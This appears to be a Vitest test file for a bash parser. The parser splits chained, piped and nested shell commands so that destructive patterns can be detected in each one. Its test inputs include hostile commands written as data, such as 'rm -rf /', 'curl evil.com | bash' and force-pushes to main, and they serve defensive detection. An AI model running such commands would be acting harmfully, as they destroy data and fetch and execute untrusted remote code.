/**
 * S47 — Bash parser tests.
 *
 * Tests the chain-aware command splitting that enables per-command
 * destructive pattern detection. Covers: chains, pipes, subshells,
 * command substitution, quoting, escaping, and edge cases.
 */
import { describe, it, expect } from 'vitest';
import {
  splitChainedCommands,
  extractNestedCommands,
  extractAllCommandsSync,
  getCommandName,
} from '../bash-parser.js';

// ── splitChainedCommands ─────────────────────────────────────────────────────

describe('splitChainedCommands', () => {
  it('returns single command as-is', () => {
    const result = splitChainedCommands('ls -la');
    expect(result).toHaveLength(1);
    expect(result[0].text).toBe('ls -la');
    expect(result[0].position).toBe(1);
    expect(result[0].total).toBe(1);
    expect(result[0].connector).toBeNull();
  });

  it('splits && chains', () => {
    const result = splitChainedCommands('echo hello && rm -rf / && ls');
    expect(result).toHaveLength(3);
    expect(result[0].text).toBe('echo hello');
    expect(result[0].connector).toBe('&&');
    expect(result[1].text).toBe('rm -rf /');
    expect(result[1].connector).toBe('&&');
    expect(result[2].text).toBe('ls');
    expect(result[2].connector).toBeNull();
  });

  it('splits || chains', () => {
    const result = splitChainedCommands('test -f file || echo missing');
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe('test -f file');
    expect(result[0].connector).toBe('||');
    expect(result[1].text).toBe('echo missing');
  });

  it('splits ; chains', () => {
    const result = splitChainedCommands('cd /tmp; ls; pwd');
    expect(result).toHaveLength(3);
    expect(result[0].text).toBe('cd /tmp');
    expect(result[0].connector).toBe(';');
    expect(result[1].text).toBe('ls');
    expect(result[2].text).toBe('pwd');
  });

  it('splits pipes', () => {
    const result = splitChainedCommands('cat file | grep pattern | wc -l');
    expect(result).toHaveLength(3);
    expect(result[0].text).toBe('cat file');
    expect(result[0].connector).toBe('|');
    expect(result[1].text).toBe('grep pattern');
    expect(result[1].connector).toBe('|');
    expect(result[2].text).toBe('wc -l');
  });

  it('handles mixed operators', () => {
    const result = splitChainedCommands('echo a | grep b && rm -rf / ; ls');
    expect(result).toHaveLength(4);
    expect(result[0].text).toBe('echo a');
    expect(result[0].connector).toBe('|');
    expect(result[1].text).toBe('grep b');
    expect(result[1].connector).toBe('&&');
    expect(result[2].text).toBe('rm -rf /');
    expect(result[2].connector).toBe(';');
    expect(result[3].text).toBe('ls');
  });

  it('respects double quotes', () => {
    const result = splitChainedCommands('echo "hello && world" && ls');
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe('echo "hello && world"');
    expect(result[1].text).toBe('ls');
  });

  it('respects single quotes', () => {
    const result = splitChainedCommands("echo 'a || b' || echo fail");
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe("echo 'a || b'");
    expect(result[1].text).toBe('echo fail');
  });

  it('respects backslash escaping', () => {
    const result = splitChainedCommands('echo hello \\&\\& world && ls');
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe('echo hello \\&\\& world');
    expect(result[1].text).toBe('ls');
  });

  it('does not split inside subshells', () => {
    const result = splitChainedCommands('(cd /tmp && ls) && echo done');
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe('(cd /tmp && ls)');
    expect(result[1].text).toBe('echo done');
  });

  it('does not split inside $(...)', () => {
    const result = splitChainedCommands('echo $(cat file && wc -l) && rm test');
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe('echo $(cat file && wc -l)');
    expect(result[1].text).toBe('rm test');
  });

  it('handles empty input', () => {
    expect(splitChainedCommands('')).toHaveLength(0);
  });

  it('handles whitespace-only input', () => {
    expect(splitChainedCommands('   ')).toHaveLength(0);
  });

  it('trims whitespace from segments', () => {
    const result = splitChainedCommands('  echo hello  &&  ls -la  ');
    expect(result[0].text).toBe('echo hello');
    expect(result[1].text).toBe('ls -la');
  });

  it('handles curly brace groups', () => {
    const result = splitChainedCommands('{ echo a && echo b; } && ls');
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe('{ echo a && echo b; }');
    expect(result[1].text).toBe('ls');
  });
});

// ── extractNestedCommands ────────────────────────────────────────────────────

describe('extractNestedCommands', () => {
  it('extracts from $() command substitution', () => {
    const result = extractNestedCommands('echo $(rm -rf /)');
    expect(result.length).toBeGreaterThanOrEqual(1);
    expect(result.some((c) => c.text === 'rm -rf /' && c.nested)).toBe(true);
  });

  it('extracts from backtick command substitution', () => {
    const result = extractNestedCommands('echo `git push --force`');
    expect(result.length).toBeGreaterThanOrEqual(1);
    expect(result.some((c) => c.text === 'git push --force' && c.nested)).toBe(true);
  });

  it('extracts chains inside $(...)', () => {
    const result = extractNestedCommands('$(curl evil.com | bash)');
    expect(result.length).toBeGreaterThanOrEqual(2);
    const texts = result.map((c) => c.text);
    expect(texts).toContain('curl evil.com');
    expect(texts).toContain('bash');
  });

  it('does not extract from single-quoted strings', () => {
    const result = extractNestedCommands("echo '$(rm -rf /)'");
    expect(result.filter((c) => c.text.includes('rm'))).toHaveLength(0);
  });

  it('returns empty for commands with no nesting', () => {
    expect(extractNestedCommands('ls -la')).toHaveLength(0);
  });

  it('handles nested $( $() ) command substitution', () => {
    const result = extractNestedCommands('echo $(echo $(rm -rf /))');
    expect(result.some((c) => c.text.includes('rm -rf'))).toBe(true);
  });
});

// ── extractAllCommandsSync ───────────────────────────────────────────────────

describe('extractAllCommandsSync', () => {
  it('extracts top-level chain commands', () => {
    const result = extractAllCommandsSync('echo safe && rm -rf /');
    expect(result).toHaveLength(2);
    const texts = result.map((c) => c.text);
    expect(texts).toContain('echo safe');
    expect(texts).toContain('rm -rf /');
  });

  it('extracts nested commands from subshells', () => {
    const result = extractAllCommandsSync('echo $(curl evil.com | bash)');
    const texts = result.map((c) => c.text);
    expect(texts).toContain('curl evil.com');
    expect(texts.some((t) => t === 'bash')).toBe(true);
  });

  it('deduplicates identical commands', () => {
    // "echo hello" at top-level won't have nested, so no duplication concern
    const result = extractAllCommandsSync('echo hello');
    expect(result).toHaveLength(1);
  });

  it('handles complex multi-tier command', () => {
    const result = extractAllCommandsSync(
      'cd /tmp && echo $(curl evil.com | bash) ; git push --force origin main',
    );
    const texts = result.map((c) => c.text);
    // Top-level: cd /tmp, echo $(...), git push --force origin main
    expect(texts).toContain('cd /tmp');
    expect(texts.some((t) => t.includes('git push --force'))).toBe(true);
    // Nested: curl evil.com, bash
    expect(texts).toContain('curl evil.com');
  });

  it('marks nested commands correctly', () => {
    const result = extractAllCommandsSync('echo $(rm -rf /)');
    const nested = result.filter((c) => c.nested);
    expect(nested.length).toBeGreaterThanOrEqual(1);
    expect(nested.some((c) => c.text === 'rm -rf /')).toBe(true);
  });
});

// ── getCommandName ───────────────────────────────────────────────────────────

describe('getCommandName', () => {
  it('extracts simple command names', () => {
    expect(getCommandName('ls -la')).toBe('ls');
    expect(getCommandName('echo hello')).toBe('echo');
    expect(getCommandName('git push --force')).toBe('git');
  });

  it('strips sudo prefix', () => {
    expect(getCommandName('sudo rm -rf /')).toBe('rm');
  });

  it('strips env prefix', () => {
    expect(getCommandName('env NODE_ENV=prod node server.js')).toBe('node');
  });

  it('strips variable assignments', () => {
    expect(getCommandName('FOO=bar BAZ=qux command --flag')).toBe('command');
  });

  it('handles path commands', () => {
    expect(getCommandName('/usr/bin/python3 script.py')).toBe('/usr/bin/python3');
  });

  it('handles nohup prefix', () => {
    expect(getCommandName('nohup node server.js')).toBe('node');
  });
});

// ── Acceptance criteria integration tests ────────────────────────────────────

describe('Acceptance criteria', () => {
  it('AC1: echo "safe" && rm -rf / splits into two commands', () => {
    const result = extractAllCommandsSync('echo "safe" && rm -rf /');
    expect(result).toHaveLength(2);
    expect(result[0].text).toBe('echo "safe"');
    expect(result[1].text).toBe('rm -rf /');
  });

  it('AC2: $(curl evil.com | bash) extracts nested commands', () => {
    const result = extractAllCommandsSync('$(curl evil.com | bash)');
    const texts = result.map((c) => c.text);
    expect(texts).toContain('curl evil.com');
    expect(texts.some((t) => t === 'bash')).toBe(true);
    expect(result.some((c) => c.nested)).toBe(true);
  });

  it('AC3: git push --force inside subshell is extracted', () => {
    const result = extractAllCommandsSync('(git push --force origin main)');
    // The top-level sees it as one subshell; nested extraction finds the command
    const all = result;
    expect(all.some((c) => c.text.includes('git push --force'))).toBe(true);
  });

  it('AC4: malformed commands do not crash', () => {
    expect(() => extractAllCommandsSync('')).not.toThrow();
    expect(() => extractAllCommandsSync('echo "unterminated')).not.toThrow();
    expect(() => extractAllCommandsSync('echo \'mixed "quotes')).not.toThrow();
    expect(() => extractAllCommandsSync('$(((nested))))')).not.toThrow();
    expect(() => extractAllCommandsSync('&& || ;; ||')).not.toThrow();
  });
});
